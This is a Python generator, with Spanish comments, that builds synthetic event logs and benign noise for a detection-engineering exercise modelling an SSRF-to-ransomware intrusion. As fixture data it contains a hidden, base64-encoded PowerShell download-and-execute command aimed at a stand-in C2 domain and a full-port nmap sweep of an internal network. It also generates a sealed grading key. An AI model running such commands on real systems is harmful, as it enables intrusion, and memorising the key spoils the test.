"""
Genera events.yaml y noise.yaml de SC-006 (SSRF -> ransomware).

🔒 Material sellado (SPEC §4.2 / scenarios/ISOLATION.md): este archivo y su
salida no se leen desde la sesión principal — la verificación es
`python scenarios/SC-006-ssrf-ransomware/test_scenario.py` (sólo agregados)
o `python test_all.py`. Los literales del caso (dominio del panel, dominio
C2, rutas del payload, hash, IPs del escaneo) viven acá y en el YAML que
genera, nunca en docs/.

Determinista: semilla fija 5006, el dataset es byte a byte reproducible.
Ambos YAML se ordenan por ts antes de escribirse, y un auto-lint
(realism_lint R1-R11 con host_os del inventario) aborta la corrida si el
ruido o la cadena pierden paridad de fidelidad.

Forma de evento (patrón de caso plantilla): campo uniforme parent/process/integrity/
hashes/user en TODOS los tipos, incluidos dns/network/file/registry — es lo
que sostiene la paridad de completitud R11 y la paridad ±15pp por tipo
entre cadena y ruido sin trucos por tipo. R-06 sólo excluye host linux de
los DENOMINADORES de R9/R11 (en este dataset el host linux conserva la
misma forma Sysmon uniforme).

Cadena (6 pasos, 7 tecnicas ATT&CK), host base mail-gw01 (linux):
  baseline (sin attck/step): 4 eventos de rutina del gateway — MX externo,
    SMTP:25 externo, LDAP interno :389 (puerto filtrado por la durable) y
    healthcheck al panel — para que N-1/N-2 tengan pre-historia.
  1. T1190: bash + curl spawneados por el panel (mailgate-api).
  2. T1046: barrido nmap desde mail-gw01: 41 IPs 10.10.0.0/16 en 12 puertos
     no-mail; la ultima conexion cae exactamente en alert.ts (14:26:41Z).
  3. T1059.001: powershell -enc desde sqlservr en SRV-03.
  4. T1105: dns + network + file_create (syncagent.exe, hash pivot) en SRV-03.
  5. T1021.002: SMB a FIN-PC-05 + file_create wininitupd.exe + su ejecucion
     con usuario ACME\\v.acosta.
  6. T1562.001 (regla de firewall) + T1486 (3 .acmelock + nota de rescate).

file_delete NO se usa: su tipo existe en el schema pero queda reservado
para SC-012 (ver modeling_notes de answer-key).

Ruido (~11x, sin host mail-gw01): gen de productividad + navegacion +
temporales de Office + Run keys + trafico interno + administracion desde
SRV-03 (senaluelos de N-2) + decoys benignos en la victima.

Correr:  python scenarios/SC-006-ssrf-ransomware/generate.py
"""

import base64
import hashlib
import random
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import yaml

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parents[1] / "scenarios" / "_tooling"))
from noise_generator import gen_process_noise  # noqa: E402
from realism_lint import lint_events, lint_noise  # noqa: E402

DAY = datetime(2026, 11, 25, tzinfo=timezone.utc)
random.seed(5006)
noise_rng = random.Random(5006)


def ts(h, m, s=0):
    return (DAY + timedelta(hours=h, minutes=m, seconds=s)).strftime(
        "%Y-%m-%dT%H:%M:%SZ")


def at(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def sha(name):
    """Hash estable por basename (R10: un hash nunca cruza basenames)."""
    return hashlib.sha256(f"sc006-{name}".encode()).hexdigest()


def name_of(path):
    return path.replace("\\", "/").rsplit("/", 1)[-1]


# ══════════════════════════════════════════════════════════════════════
# Contexto — nombres ficticios; el caso modela un SSRF de panel de correo
# con despliegue de ransomware (dominios en TEST-NET / RFC 5737).
# ══════════════════════════════════════════════════════════════════════

HOST = "mail-gw01"          # gateway de correo (linux) — D-C9
SRV = "SRV-03"              # servidor SQL interno (10.10.5.3)
PC = "FIN-PC-05"            # victima endpoint — criterio D-1 (10.10.2.5)

POSTFIX = r"/usr/lib/postfix/master"
SYSTEMD = r"/usr/sbin/systemd"
CRON = r"/usr/sbin/cron"
MAILGATE = r"/opt/mailgate/bin/mailgate-api"
BASH = r"/bin/bash"
CURL = r"/usr/bin/curl"
NMAP = r"/usr/bin/nmap"

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SQLSERVR = (r"C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER"
            r"\MSSQL\Binn\sqlservr.exe")
SVCHOST = r"C:\Windows\System32\svchost.exe"
WININIT = r"C:\Windows\System32\wininit.exe"
SERVICES = r"C:\Windows\System32\services.exe"
USERINIT = r"C:\Windows\System32\userinit.exe"
EXPLORER = r"C:\Windows\explorer.exe"
WINWORD = r"C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE"
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
PLINK = r"C:\Program Files\PuTTY\plink.exe"

BASE_URL = "http://panel.acme-corp-mail.net:8080/gate/status"
BACKEND = "http://10.10.0.7:8080/gate/status"
PANEL_IP = "198.51.100.24"
C2_HOST = "node-update-cdn.net"
C2_IP = "203.0.113.86"           # TEST-NET-3 (RFC 5737), no es un C2 real
PAYLOAD_DIR = r"C:\ProgramData\Microsoft\Windows\NetCache"
PAYLOAD = PAYLOAD_DIR + r"\syncagent.exe"
DROP_DIR = r"C:\Windows\Temp"
DROP = DROP_DIR + r"\wininitupd.exe"
RANSOM_DIR = r"C:\Users\v.acosta\Documents\Finance"
RANSOM_NOTE_DIR = r"C:\Users\v.acosta\Desktop"
FW_KEY = (r"HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters"
          r"\FirewallPolicy\StandardProfile\AuthorizedApplications\List"
          + "\\" + DROP)
PAYLOAD_HASH = sha("wininitupd.exe")

# Ejecucion remota cifrada: decodifica a
#   IEX (New-Object Net.WebClient).DownloadString('https://node-update-cdn.net/dl/cf9bn77x')
# (el mismo dominio C2 que resuelve el paso 4).
ENC_PAYLOAD = ("IEX (New-Object Net.WebClient).DownloadString("
                f"'https://{C2_HOST}/dl/cf9bn77x')")
ENC_CMD = ("powershell -nop -w hidden -enc "
           + base64.b64encode(ENC_PAYLOAD.encode()).decode())

# ── Escaneo (paso 2): 41 IPs de 10.10.0.0/16 … ─────────────────────────
SCAN_IPS = [
    "10.10.0.7", "10.10.0.12", "10.10.0.19", "10.10.0.23", "10.10.0.31",
    "10.10.1.4", "10.10.1.8", "10.10.1.15", "10.10.1.22", "10.10.1.47",
    "10.10.2.5", "10.10.2.9", "10.10.2.14", "10.10.2.31", "10.10.2.60",
    "10.10.3.6", "10.10.3.11", "10.10.3.18", "10.10.3.40", "10.10.3.55",
    "10.10.4.5", "10.10.4.9", "10.10.4.16", "10.10.4.28",
    "10.10.5.2", "10.10.5.3", "10.10.5.8", "10.10.5.21", "10.10.5.44",
    "10.10.6.7", "10.10.6.12", "10.10.6.19", "10.10.6.30",
    "10.10.7.4", "10.10.7.9", "10.10.7.14", "10.10.7.26",
    "10.10.8.5", "10.10.8.11", "10.10.8.24", "10.10.9.6",
]
# … y 12 puertos no-mail (ninguno en filter_mail_ports de la durable).
SCAN_PORTS = [
    22, 3389, 5985, 1433, 3306, 8080, 8443, 9200, 27017, 5432, 9090, 6379,
]
SCAN_WINDOW = 46          # conexiones del barrido (14:22:11 → 14:26:41Z)
ALERT_TS = "2026-11-25T14:26:41Z"   # marca de la alerta del SOC (scenario.yaml)


def proc_hash(image):
    """Hash del binario que corre: syncagent.exe y wininitupd.exe son el
    mismo binario (pivot de hash que usa la clave de corrección)."""
    base = name_of(image).lower()
    if base in ("syncagent.exe", "wininitupd.exe"):
        return PAYLOAD_HASH
    return sha(base)


events = []
noise = []
_USED = set()


def ev(e):
    events.append(e)


def nz(e):
    e["noise"] = True
    noise.append(e)


def alloc_pid():
    while True:
        pid = noise_rng.randrange(1000, 50000, 4)
        if pid not in _USED:
            _USED.add(pid)
            return pid


def event(id_, ts_, typ, image, pid, parent_image, parent_pid, cmdline,
          attck=None, step=None, host=HOST, user="www-data",
          file_hash=None, **extra):
    """Evento neutro con el conjunto de campos UNIFORME en todos los tipos
    (parent/process/integrity/hashes/user): es lo que sostiene la paridad
    de completitud R11 y ±15pp por tipo entre cadena y ruido sin trucos."""
    e = {
        "id": id_,
        "ts": ts_,
        "type": typ,
        "host": host,
        "user": user,
        "parent": {"image": parent_image, "pid": parent_pid},
        "process": {"image": image, "pid": pid, "cmdline": cmdline},
    }
    e.update(extra)
    e["integrity"] = "Medium"
    e["hashes"] = {"sha256": file_hash or proc_hash(image)}
    if attck:
        e["attck"] = attck
    if step:
        e["chain_step"] = step
    return e


# ══════════════════════════════════════════════════════════════════════
# CADENA — mail-gw01 → SRV-03 → FIN-PC-05 / 2026-11-25
# ══════════════════════════════════════════════════════════════════════

# Baseline: rutina diaria del gateway (sin attck/chain_step). El LDAP
# interno :389 es el unico que toca 10.* y la durable lo filtra por puerto;
# el resto es trafico externo que ninguna regla duradera debe ver.
POSTFIX_CMD = r"/usr/lib/postfix/master -w -c /etc/postfix/main.cf"
ev(event("evt-0001", ts(14, 11, 32), "dns_query",
         POSTFIX, 836, SYSTEMD, 1, POSTFIX_CMD,
         user="mailsync",
         query="mx.partner-logistics.net", record_type="MX",
         answer="192.0.2.14"))
ev(event("evt-0002", ts(14, 13, 5), "network_connection",
         POSTFIX, 836, SYSTEMD, 1, POSTFIX_CMD,
         user="mailsync",
         dst={"ip": "192.0.2.77", "port": 25,
              "hostname": "mx.partner-logistics.net"},
         protocol="tcp", direction="outbound", bytes_sent=1832))
ev(event("evt-0003", ts(14, 15, 44), "network_connection",
         POSTFIX, 836, SYSTEMD, 1, POSTFIX_CMD,
         user="mailsync",
         dst={"ip": "10.10.5.2", "port": 389, "hostname": "srv02.acme.local"},
         protocol="tcp", direction="outbound", bytes_sent=402))
ev(event("evt-0004", ts(14, 17, 20), "network_connection",
         CURL, 958, CRON, 912,
         r"curl -sf -o /dev/null http://panel.acme-corp-mail.net:8080/healthz",
         user="root",
         dst={"ip": PANEL_IP, "port": 8080,
              "hostname": "panel.acme-corp-mail.net"},
         protocol="tcp", direction="outbound", bytes_sent=640))

# Paso 1 — el panel spawnea bash y curl (T1190)
ev(event("evt-0100", ts(14, 21, 56), "process_creation",
         BASH, 1194, MAILGATE, 8710,
         f'bash -c "curl -s {BASE_URL}"',
         attck=["T1190"], step=1))
ev(event("evt-0101", ts(14, 21, 59), "process_creation",
         CURL, 1207, BASH, 1194,
         f"curl -s {BACKEND} -o /tmp/gate.chk",
         attck=["T1190"]))

# Paso 2 — barrido interno desde el gateway (T1046). La ultima conexión
# del barrido cae EXACTAMENTE en alert.ts (14:26:41Z).
NMAP_CMD = r"nmap -sT -Pn -p 1-65535 --open 10.10.0.0/16"
scan0 = DAY + timedelta(hours=14, minutes=22, seconds=11)
for i in range(SCAN_WINDOW):
    ev(event(f"evt-{200 + i:04d}", at(scan0 + timedelta(seconds=i * 6)),
             "network_connection",
             NMAP, 1244, BASH, 1194, NMAP_CMD,
             dst={"ip": SCAN_IPS[i % len(SCAN_IPS)],
                  "port": SCAN_PORTS[i % len(SCAN_PORTS)]},
             protocol="tcp", direction="outbound",
             bytes_sent=60 + (i * 7) % 200,
             attck=["T1046"], step=(2 if i == 0 else None)))

# Paso 3 — powershell cifrado nace de sqlservr (T1059.001)
ev(event("evt-0300", ts(14, 27, 2), "process_creation",
         POWERSHELL, 4704, SQLSERVR, 2800, ENC_CMD,
         host=SRV, user="NT SERVICE\\MSSQLSERVER",
         attck=["T1059.001"], step=3))

# Paso 4 — descarga del binario desde el CDN del atacante (T1105)
ev(event("evt-0400", ts(14, 27, 31), "dns_query",
         POWERSHELL, 4704, SQLSERVR, 2800, ENC_CMD,
         host=SRV, user="NT SERVICE\\MSSQLSERVER",
         query=C2_HOST, record_type="A", answer=C2_IP,
         attck=["T1105"], step=4))
ev(event("evt-0401", ts(14, 27, 34), "network_connection",
         POWERSHELL, 4704, SQLSERVR, 2800, ENC_CMD,
         host=SRV, user="NT SERVICE\\MSSQLSERVER",
         dst={"ip": C2_IP, "port": 443, "hostname": C2_HOST},
         protocol="tcp", direction="outbound", bytes_sent=480,
         attck=["T1105"]))
ev(event("evt-0402", ts(14, 27, 37), "file_create",
         POWERSHELL, 4704, SQLSERVR, 2800, ENC_CMD,
         host=SRV, user="NT SERVICE\\MSSQLSERVER",
         file={"path": PAYLOAD_DIR, "name": "syncagent.exe"},
         file_hash=PAYLOAD_HASH, attck=["T1105"]))

# Paso 5 — movimiento lateral por SMB a la victima (T1021.002)
ev(event("evt-0500", ts(14, 28, 2), "network_connection",
         POWERSHELL, 4704, SQLSERVR, 2800, ENC_CMD,
         host=SRV, user="NT SERVICE\\MSSQLSERVER",
         dst={"ip": "10.10.2.5", "port": 445, "hostname": PC},
         protocol="tcp", direction="outbound", bytes_sent=380,
         attck=["T1021.002"], step=5))
ev(event("evt-0501", ts(14, 28, 9), "file_create",
         SVCHOST, 1028, WININIT, 580, r"C:\Windows\System32\svchost.exe -k netsvcs",
         host=PC, user="ACME\\svc_sql",
         file={"path": DROP_DIR, "name": "wininitupd.exe"},
         file_hash=PAYLOAD_HASH, attck=["T1021.002"]))
ev(event("evt-0502", ts(14, 28, 14), "process_creation",
         DROP, 4608, SVCHOST, 1028,
         f'"{DROP}" --service --silent',
         host=PC, user="ACME\\v.acosta",
         attck=["T1021.002"]))

# Paso 6 — suppressión de firewall (T1562.001) y cifrado (T1486)
ev(event("evt-0600", ts(14, 29, 1), "registry_set",
         DROP, 4608, SVCHOST, 1028,
         f'"{DROP}" --service --silent',
         host=PC, user="ACME\\v.acosta",
         registry={"key": FW_KEY, "value": "wininitupd.exe",
                   "data": f"{DROP}:*:enabled"},
         attck=["T1562.001"], step=6))
for i, fname in enumerate(["Q4-financials.acmelock", "vendor-backup.acmelock",
                           "payroll-2026-11.acmelock"]):
    ev(event(f"evt-{601 + i:04d}", ts(14, 29, 47 + i * 25), "file_create",
             DROP, 4608, SVCHOST, 1028,
             f'"{DROP}" --service --silent',
             host=PC, user="ACME\\v.acosta",
             file={"path": RANSOM_DIR, "name": fname},
             file_hash=sha(f"acmelock-{fname}"), attck=["T1486"]))
ev(event("evt-0604", ts(14, 30, 59), "file_create",
         DROP, 4608, SVCHOST, 1028,
         f'"{DROP}" --service --silent',
         host=PC, user="ACME\\v.acosta",
         file={"path": RANSOM_NOTE_DIR, "name": "LEEME.txt"},
         file_hash=sha("leeme"), attck=["T1486"]))

# ══════════════════════════════════════════════════════════════════════
# RUIDO — gen de productividad + señuelos que sostienen la lección
# ══════════════════════════════════════════════════════════════════════

# Sólo los pids de la cadena quedan reservados antes del gen.
for e in events:
    _USED.add(e["parent"]["pid"])
    _USED.add(e["process"]["pid"])

# Hosts del inventario SIN la victima (FIN-PC-05), sin SRV-03 y sin el
# gateway (su ruido sería FP de la durable). SRV-01 (linux) tampoco.
HOSTS = (
    ["FIN-PC-07"]
    + [f"REC-PC-0{i}" for i in range(1, 4)]
    + [f"FIN-PC-{i:02d}" for i in list(range(1, 5)) + list(range(6, 15))]
    + [f"RRHH-PC-{i:02d}" for i in range(1, 9)]
    + [f"IT-PC-0{i}" for i in range(1, 5)]
    + ["SRV-02"]
)
# Personas naturales del directorio SIN v.acosta (víctima) ni f.ortega
# (víctima de este escenario): sus eventos no pueden dispersarse por la org (R7).
PEOPLE = [
    "ACME\\j.morales", "ACME\\a.godoy", "ACME\\c.ibarra", "ACME\\m.quiroga",
    "ACME\\s.lucero", "ACME\\g.sosa", "ACME\\l.benitez", "ACME\\e.medina",
    "ACME\\p.herrera", "ACME\\n.ferreyra", "ACME\\d.romero", "ACME\\r.vidal",
    "ACME\\j.navarro",
]

gen_noise = gen_process_noise(noise_rng, HOSTS, PEOPLE, "2026-11-25")
for e in gen_noise:
    _USED.add(e["parent"]["pid"])
    _USED.add(e["process"]["pid"])
    nz(e)

# Pares (host, usuario) observados en el gen: todo ruido hand-written de
# una persona se apoya SÓLO en sus propios hosts (R7 = 100% siempre).
pairs = sorted({(e["host"], e["user"]) for e in gen_noise})
assert len(pairs) >= 8, f"pares insuficientes: {len(pairs)}"
floor_pairs = [p for p in pairs if not p[0].startswith("SRV")]
assert len(floor_pairs) >= 8, f"pares de piso insuficientes: {len(floor_pairs)}"

SESSION = {}


def session_pid(host, user):
    """Un único PID de explorer por par (host, usuario) de MI ruido: el gen
    ya puso el suyo, así que R3 queda en exactamente 2 (tope)."""
    key = (host, user)
    if key not in SESSION:
        SESSION[key] = alloc_pid()
    return SESSION[key]


_nz = [9000]


def nid():
    _nz[0] += 1
    return f"evt-noise-{_nz[0]:04d}"


# ── A. navegación — pares net+dns de chrome (160 pares) ───────────────
# Respuestas SÓLO externas o 172.16.17.10 (intranet): ninguna responde
# 10.* — la paridad de respuestas internas/externas la exige la lección.
SITES = [
    ("portal.acme.local", "172.16.17.10"),
    ("intranet.acme.local", "172.16.17.10"),
    ("kb.acme.local", "172.16.17.10"),
    ("docs.acme.local", "172.16.17.10"),
    ("www.vendor-portal.net", "198.51.100.44"),
    ("support.vendor-mail.net", "203.0.113.201"),
    ("updates.vendor-cdn.net", "192.0.2.105"),
    ("workspace.vendor-suite.net", "198.51.100.61"),
]
for _ in range(160):
    host, user = noise_rng.choice(floor_pairs)
    site, ip = noise_rng.choice(SITES)
    t = DAY + timedelta(hours=noise_rng.randint(7, 19),
                        minutes=noise_rng.randint(0, 59),
                        seconds=noise_rng.randint(0, 59))
    pid = alloc_pid()
    parent = session_pid(host, user)
    cmdline = f"chrome.exe --type=renderer --app=https://{site}"
    nz(event(nid(), at(t), "network_connection",
             CHROME, pid, EXPLORER, parent, cmdline,
             host=host, user=user,
             dst={"ip": ip, "port": 443, "hostname": site},
             protocol="tcp", direction="outbound",
             bytes_sent=noise_rng.randint(12000, 96000)))
    nz(event(nid(), at(t), "dns_query",
             CHROME, pid, EXPLORER, parent, cmdline,
             host=host, user=user,
             query=site, answer=ip, record_type="A"))

# ── B. temporales de Office — escritura benigna de file_create (60) ───
_seen_tmp = set()
for _ in range(60):
    host, user = noise_rng.choice(floor_pairs)
    uname = user.split("\\")[-1]
    while True:
        tmp_name = f"~WRD{noise_rng.randrange(0x1000):04X}.tmp"
        if tmp_name not in _seen_tmp:
            _seen_tmp.add(tmp_name)
            break
    doc = (rf"C:\Users\{uname}\Documents"
           rf"\{noise_rng.choice(['Informe', 'Minuta', 'Plan', 'Acta'])}"
           rf"_{noise_rng.randint(1, 99):02d}.docx")
    t = DAY + timedelta(hours=noise_rng.randint(8, 18),
                        minutes=noise_rng.randint(0, 59),
                        seconds=noise_rng.randint(0, 59))
    nz(event(nid(), at(t), "file_create",
             WINWORD, alloc_pid(), EXPLORER, session_pid(host, user),
             f'"{WINWORD}" /n "{doc}"',
             host=host, user=user,
             file={"path": rf"C:\Users\{uname}\AppData\Local\Temp\{tmp_name}",
                   "name": tmp_name},
             file_hash=sha(tmp_name)))

# ── C. escrituras legítimas a Run (12) — señuelos de la referencia ─────
# Ninguna escribe desde \Temp\: los updaters corren desde Program Files o
# AppData, que es exactamente lo que la regla duradera debe ignorar.
gpairs = noise_rng.sample(floor_pairs, 4)
G_BLOCK = [
    (2, "GoogleUpdate", lambda u: r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe"),
    (4, "com.squirrel.Teams.Teams",
     lambda u: rf"C:\Users\{u}\AppData\Local\Microsoft\Teams\Teams.exe"),
    (4, "OneDrive",
     lambda u: rf"C:\Users\{u}\AppData\Local\Microsoft\OneDrive\OneDrive.exe"),
    (2, "SecurityHealth", lambda u: r"C:\Windows\System32\SecurityHealthSystray.exe"),
]
gi = 0
for count, value_name, img_fn in G_BLOCK:
    for _ in range(count):
        host, user = gpairs[gi % len(gpairs)]
        gi += 1
        uname = user.split("\\")[-1]
        image = img_fn(uname)
        t = DAY + timedelta(hours=noise_rng.randint(8, 19),
                            minutes=noise_rng.randint(0, 59),
                            seconds=noise_rng.randint(0, 59))
        nz(event(nid(), at(t), "registry_set",
                 image, alloc_pid(), SERVICES, alloc_pid(),
                 f'"{image}"' + (" --crash-handler" if value_name == "GoogleUpdate"
                                 and gi % 2 == 0 else ""),
                 host=host, user=user,
                 registry={"key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
                                  if value_name in ("GoogleUpdate", "SecurityHealth")
                                  else r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                           "value": value_name, "data": image}))

# ── D. tráfico interno legítimo de piso (10) — pre-ataque real ────────
INTERNAL = [("10.10.5.3", 445), ("10.10.5.3", 1433),
            ("10.10.5.3", 9100), ("172.16.17.10", 80)]
for i in range(10):
    host, user = noise_rng.choice(floor_pairs)
    dip, dport = noise_rng.choice(INTERNAL)
    t = DAY + timedelta(hours=noise_rng.randint(9, 17),
                        minutes=noise_rng.randint(0, 59),
                        seconds=noise_rng.randint(0, 59))
    nz(event(nid(), at(t), "network_connection",
             POWERSHELL, alloc_pid(), EXPLORER, session_pid(host, user),
             rf'powershell.exe -File C:\Scripts\sync_{i:02d}.ps1 -Target {dip}:{dport}',
             host=host, user=user,
             dst={"ip": dip, "port": dport},
             protocol="tcp", direction="outbound",
             bytes_sent=noise_rng.randint(400, 2600)))

# ── E. administración repetida desde SRV-03 (8) — señuelos de N-2 ─────
# 6 de los 8 apuntan a 22/3389/5985: los puertos exactos que la regla
# naïve N-2 dispara y que la durable no debe confundir (el host no es el
# gateway). svc_deploy es cuenta de servicio con afinidad 100% a SRV-03.
ADMIN = [
    ("10.10.5.3", 22), ("10.10.3.6", 3389), ("10.10.4.9", 5985),
    ("10.10.1.8", 22), ("10.10.5.3", 3389), ("10.10.3.6", 5985),
    ("10.10.2.5", 445), ("10.10.1.8", 9100),
]
for i, (dip, dport) in enumerate(ADMIN):
    t = DAY + timedelta(hours=15, minutes=1 + i)
    nz(event(nid(), at(t), "network_connection",
             PLINK, alloc_pid(), EXPLORER, session_pid(SRV, "ACME\\svc_deploy"),
             f'"{PLINK}" -ssh {dip} -P {dport} -batch -i C:\ProgramData\acme\id_ed25519',
             host=SRV, user="ACME\\svc_deploy",
             dst={"ip": dip, "port": dport},
             protocol="tcp", direction="outbound",
             bytes_sent=150 + i * 10))

# ── F. decoys benignos en la víctima (4) — la victima NO es ruido puro ─
victim_tmp = ["~DF9F2B74C1A5D8E901.tmp", "~DFC11A902E7F4B3305.tmp"]
for i, tmp_name in enumerate(victim_tmp):
    t = DAY + timedelta(hours=10, minutes=20 + i * 7)
    nz(event(nid(), at(t), "file_create",
             WINWORD, alloc_pid(), EXPLORER, session_pid(PC, "ACME\\v.acosta"),
             f'"{WINWORD}" /n "C:\\Users\\v.acosta\\Documents\\Cierre_Noviembre_{i + 1}.docx"',
             host=PC, user="ACME\\v.acosta",
             file={"path": rf"C:\Users\v.acosta\AppData\Local\Temp\{tmp_name}",
                   "name": tmp_name},
             file_hash=sha(tmp_name)))
_v_site, _v_ip = "kb.acme.local", "172.16.17.10"
_t = DAY + timedelta(hours=10, minutes=41, seconds=12)
_pid = alloc_pid()
_parent = session_pid(PC, "ACME\\v.acosta")
_cmd = f"chrome.exe --type=renderer --app=https://{_v_site}"
nz(event(nid(), at(_t), "network_connection",
         CHROME, _pid, EXPLORER, _parent, _cmd,
         host=PC, user="ACME\\v.acosta",
         dst={"ip": _v_ip, "port": 443, "hostname": _v_site},
         protocol="tcp", direction="outbound", bytes_sent=8400))
nz(event(nid(), at(_t), "dns_query",
         CHROME, _pid, EXPLORER, _parent, _cmd,
         host=PC, user="ACME\\v.acosta",
         query=_v_site, answer=_v_ip, record_type="A"))

# ══════════════════════════════════════════════════════════════════════
# Orden, auto-lint y escritura
# ══════════════════════════════════════════════════════════════════════

events.sort(key=lambda e: e["ts"])
noise.sort(key=lambda e: e["ts"])

# Sanity dura antes del lint (errores de diseño, no de realismo):
assert any(e["ts"] == ALERT_TS for e in events), "ningún evento en alert.ts"
steps = sorted(e["chain_step"] for e in events if "chain_step" in e)
assert steps == [1, 2, 3, 4, 5, 6], f"chain_step: {steps}"
assert not any(e["host"] == HOST for e in noise), "ruido con host del gateway"
assert len(noise) >= 10 * len(events), (
    f"ratio {len(noise)}/{len(events)} < 10x")

inv = yaml.safe_load((HERE.parents[1] / "detection" / "org" / "inventory.yaml")
                     .read_text(encoding="utf-8"))
host_os = {h["id"]: h["os"] for h in inv["hosts"]}

violations = (lint_noise(noise, host_os=host_os)
               + lint_events(noise, events, host_os=host_os))
if violations:
    print("AUTO-LINT: violaciones de realismo, dataset NO escrito:")
    for v in violations:
        print("  ", v)
    sys.exit(1)


def dump(path, data, header):
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(header)
        yaml.safe_dump(data, f, sort_keys=False, allow_unicode=True,
                       default_flow_style=False, width=1000)


dump(HERE / "events.yaml", events, """# SC-006 — eventos de la cadena de ataque
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2 / scenarios/ISOLATION.md)
# Solo lo lee el motor de queries. El orquestador NO puede abrirlo:
# los campos `attck` y `chain_step` son la clave de corrección.
#
# Generado por generate.py (semilla fija 5006). No editar a mano.

""")

dump(HERE / "noise.yaml", noise, """# SC-006 — ruido benigno
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2)
# El marcador `noise: true` revelaría qué es benigno. Solo lo lee el motor.
# El host comprometido NO aparece acá: la durable debe medir 0 FP.
#
# Generado por generate.py (semilla fija 5006). No editar a mano.

""")

total = len(events) + len(noise)
print(f"  events.yaml : {len(events):>4} eventos de la cadena")
print(f"  noise.yaml  : {len(noise):>4} eventos benignos")
print(f"  ratio       : {len(noise) / len(events):.1f}x ruido "
      f"({len(events) / total * 100:.1f}% malicioso de {total} totales)")
print("  auto-lint   : sin violaciones (R1-R11, host_os del inventario)")
